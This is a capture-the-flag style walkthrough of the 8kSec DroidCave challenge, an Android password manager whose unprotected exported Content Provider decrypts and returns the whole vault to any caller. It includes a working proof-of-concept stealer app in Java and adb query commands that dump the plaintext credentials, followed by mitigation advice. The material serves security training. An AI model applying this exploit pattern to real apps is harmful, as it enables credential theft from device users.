---
title: "DroidCave - 8kSec (Secure Password Management)"
published: 2026-08-03
description: "A full walkthrough of the 8kSec DroidCave challenge: a password manager that exposes its vault through an exported Content Provider with no permission, so any installed app can force-decrypt and read every stored credential without a single runtime grant."
image: "/img/certs/8ksec/droidcave.jpg"
tags: [android, 8ksec, mobile-hacking-lab, content-provider, exported-components, keystore, idor, reverse-engineering]
category: "mobile"
chain: ["Malicious app (no permission)", "query /disable_encryption", "provider decrypts the vault", "query /passwords", "every credential dumped in plaintext"]
draft: false
---

## The challenge

DroidCave markets itself as *Secure Password Management*. The target package is `com.eightksec.droidcave`, and the brief is to prove that "secure" is not. The vault is stored encrypted, and the app guards it with a key in the Android Keystore - all the right building blocks. The flaw is not in the cryptography; it is in **who is allowed to ask for the data**. If the app will decrypt and hand over the vault to any process that asks over IPC, the encryption-at-rest is decoration.

Tools: **jadx-gui** for the static review, **Android Studio** for a small reader app, and **adb**.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui**. The component that matters is a `ContentProvider`, and it is declared **exported with no read or write permission**:

```xml
<provider
    android:name=".PasswordProvider"
    android:authorities="com.eightksec.droidcave.provider"
    android:exported="true"/>
```

A Content Provider is a database-shaped IPC surface. `exported="true"` with no `android:permission`, `android:readPermission`, or path-permission means **any** app on the device can `query()` it. The only remaining question is what the provider does when queried.

## Reading the provider

Following `PasswordProvider` in jadx-gui, two URIs stand out. One dumps the stored passwords; the other is the detail that makes the challenge trivial - a control URI that flips the vault's encryption **off**, decrypting every row in place:

```java
// simplified from the decompiled PasswordProvider.query()
switch (uriMatcher.match(uri)) {
    case DISABLE_ENCRYPTION:
        decryptAllPasswords();                 // uses the app's own Keystore key
        return resultCursor("Encryption disabled; all rows decrypted");
    case PASSWORDS:
        return db.query("passwords", projection, …);   // returns id/name/user/password/url/notes
}
```

`decryptAllPasswords()` runs inside DroidCave, so it has the Keystore key and happily turns the ciphertext back into plaintext - for whoever asked. The provider never checks the caller. That is the whole bug: the app is willing to be its own decryption oracle for any process on the device.

## The vulnerability

- `PasswordProvider` is **exported with no permission**, so every installed app can query it.
- A control URI (`/disable_encryption`) makes the provider **decrypt the entire vault** using the app's own Keystore key.
- A data URI (`/passwords`) then returns every field in clear text.
- No caller identity, signature, or user confirmation is checked anywhere in the path.

The Keystore-backed encryption is real, but it protects the data from nothing, because the app itself will undo it on request.

## Building the attacker app

The exploit is a reader that does exactly what any app could: query the control URI to force decryption, then query the data URI and print every credential. This is the actual PoC, two `ContentResolver.query()` calls:

```java
private static final String AUTHORITY = "com.eightksec.droidcave.provider";

private void stealPasswords() {
    ContentResolver cr = getContentResolver();

    // Step 1: force DroidCave to decrypt all passwords
    Cursor c = cr.query(
        Uri.parse("content://" + AUTHORITY + "/disable_encryption"),
        null, null, null, null);
    if (c != null) { c.moveToFirst(); c.close(); }

    // Step 2: dump every row, now in plaintext
    Cursor rows = cr.query(
        Uri.parse("content://" + AUTHORITY + "/passwords"),
        null, null, null, null);
    while (rows != null && rows.moveToNext()) {
        String name = rows.getString(rows.getColumnIndex("name"));
        String user = rows.getString(rows.getColumnIndex("username"));
        byte[] pw   = rows.getBlob(rows.getColumnIndex("password"));
        int    enc  = rows.getInt(rows.getColumnIndex("isEncrypted"));
        Log.i("DroidStealer", name + " | " + user + " | " + new String(pw) + " | enc=" + enc);
    }
    if (rows != null) rows.close();
}
```

Our app requests **no permission at all** in its manifest. The `password` column comes back as a blob, which after step 1 is plain UTF-8 - and `isEncrypted` reads back `0`, confirming the provider decrypted the row for us.

## Running it

Install both apps, open the attacker, and tap the button that calls `stealPasswords()`:

```bash
adb install -r DroidCave.apk
adb install -r DroidStealer.apk
adb shell am start -n com.example.droidstealer/.MainActivity
```

You can also prove it with no app at all, straight from `adb`, which is the clearest demonstration that the provider trusts anyone:

```bash
adb shell content query --uri content://com.eightksec.droidcave.provider/disable_encryption
adb shell content query --uri content://com.eightksec.droidcave.provider/passwords
```

The second query returns the full vault - names, usernames, URLs, notes, and the decrypted passwords.

## Mitigations

- **Do not export the provider.** Set `android:exported="false"`; a password vault has no reason to be an IPC surface for other apps.
- **If it must be exported, guard it** with a `signature`-level permission and verify the calling package's signature in `query()`.
- **Never build a "disable encryption" path.** A provider that will decrypt the whole store on request is an oracle; decryption should be tied to user authentication, not to a URI.
- **Check the caller.** Use `getCallingPackage()` / `Binder.getCallingUid()` and refuse anything that is not the app itself.
